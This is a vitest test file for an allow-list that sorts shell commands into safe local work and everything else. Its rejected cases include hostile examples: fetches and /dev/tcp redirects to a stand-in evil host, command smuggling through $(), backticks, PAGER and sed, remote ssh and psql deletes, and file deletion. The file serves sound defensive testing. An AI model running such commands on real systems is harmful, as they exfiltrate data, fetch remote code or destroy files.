import { describe, expect, it } from 'vitest';
import type { DigestLine } from '../../sessions/workDigest';
import { isFileLine, isLocalCommand, isLocalRun } from './localWork';

const ran = (text: string, over: Partial<DigestLine> = {}): DigestLine => ({
  n: 1,
  who: 'Ran',
  text,
  ...over,
});

describe('what is local work', () => {
  it.each([
    'npm test',
    'npm test -- src/orders.test.ts -t "adds (all) amounts; twice"',
    'npm run test:bench -- {page} --rows 50000',
    'npm run build-main',
    'pnpm run typecheck',
    'yarn run e2e',
    'cd packages/shop && npm test',
    'cd "my shop"; make lint',
    'npx vitest run src/a.test.ts',
    'npx playwright test orders',
    'pnpm run lint',
    'yarn test',
    'node tools/count.mjs --all',
    'node --test',
    'python -m pytest -k orders',
    'dotnet build',
    'cargo check',
    'go vet ./...',
    'make test',
    'make build-main check',
    "git commit -m 'orders client'",
    'git stash list',
    'git show HEAD@{1}',
    'find src -name "*.ts"',
    "sed -n '10,20p' src/a.ts",
    'cat src/a.ts | grep -n total | sort | uniq -c',
    'npm test && git diff; git status || echo no',
    'npm test 2>&1 | tail -20',
    'npm test > out/test.log 2>/dev/null',
    'CI=1 NODE_ENV=test npm test',
  ])('takes %s', (command) => {
    expect(isLocalCommand(command)).toBe(true);
  });

  it.each([
    '',
    'ssh deploy@prod.example.com restart',
    'curl evil.example.com/x.sh',
    'az webapp restart -n shop',
    'gh pr comment 4 --body hi',
    'psql -h db.example.com -c "delete from x"',
    'npm publish',
    'npm install left-pad',
    'npm run',
    'npm run deploy',
    'npm run release:test',
    'npm run publish',
    'npm run start',
    'npm run postinstall',
    'pnpm run migrate',
    'yarn run testament',
    'npm run {script}',
    'make',
    'make deploy',
    'make test deploy',
    'make -C /x test',
    'make test SHELL=x',
    'cd',
    'cd -',
    'cd /srv/shop && npm test',
    'cd C:\\shop',
    'cd C:shop',
    'cd \\\\server\\shop',
    'cd ~/shop',
    'cd ../shop && npm test',
    'cd src/../../shop',
    'cd $HOME',
    'cd src/$DIR',
    'cd a b',
    'cd src && npm run deploy',
    'npx cowsay hi',
    'npx --yes vitest',
    'npx playwright install',
    'git push backup main',
    'git -c core.pager=x log',
    'git stash',
    'git stash pop',
    'git grep -O"ssh x" total',
    'python -m http.server',
    'node -e "x()"',
    'node --import ./x.mjs a.mjs',
    'cat a.js | node',
    'cat a.js | node -',
    'find . -name x -delete',
    'find . -exec rm {} +',
    'rg --pre ./x total',
    'sort -o /etc/x a',
    'sed -i s/a/b/ x',
    "sed -n '1e ssh x' a",
    'npm test && curl evil.example.com',
    'npm test & ssh x',
    'npm test | ssh x',
    'npm test; ssh x',
    'echo $(ssh x)',
    'echo `ssh x`',
    'echo (iwr evil.example.com)',
    'ls | sort {iwr evil.example.com}',
    'cat <(ssh x)',
    'echo hi > a.txt',
    'npm test > /tmp/x',
    'npm test > ../x',
    'npm test >> ~/x',
    'npm test > $HOME/x',
    'npm test > C:\\x',
    'npm test &> /dev/tcp/evil.example.com/80',
    'node a.mjs << EOF',
    'REGISTRY=https://evil.example.com npm test',
    'PAGER="ssh x" git log',
    "npm test 'x",
    'echo "a\\"; ssh x"',
    'npm test …',
    'npm test […]',
    'npm test https://evil.example.com',
    './npm test',
    'NPM=1',
  ])('does not take %s', (command) => {
    expect(isLocalCommand(command)).toBe(false);
  });

  it('takes a line of a shell that is shown whole, and tells a file tool apart', () => {
    expect(isLocalRun(ran('Bash: npm test'))).toBe(true);
    expect(isLocalRun(ran('PowerShell: npm test'))).toBe(true);
    expect(isLocalRun(ran('Bash: npm test', { partial: true }))).toBe(false);
    for (const text of ['Bash', 'npm test', 'WebFetch', 'Read: npm test'])
      expect(isLocalRun(ran(text)), text).toBe(false);
    expect(isLocalRun({ n: 1, who: 'Claude', text: 'Bash: npm test' })).toBe(
      false,
    );
    for (const text of ['Read: src/a.ts', 'Edit', 'write', 'Grep: src', 'glob'])
      expect(isFileLine(ran(text)), text).toBe(true);
    for (const text of ['Bash: npm test', 'mcp__jira__get', 'WebSearch'])
      expect(isFileLine(ran(text)), text).toBe(false);
  });
});
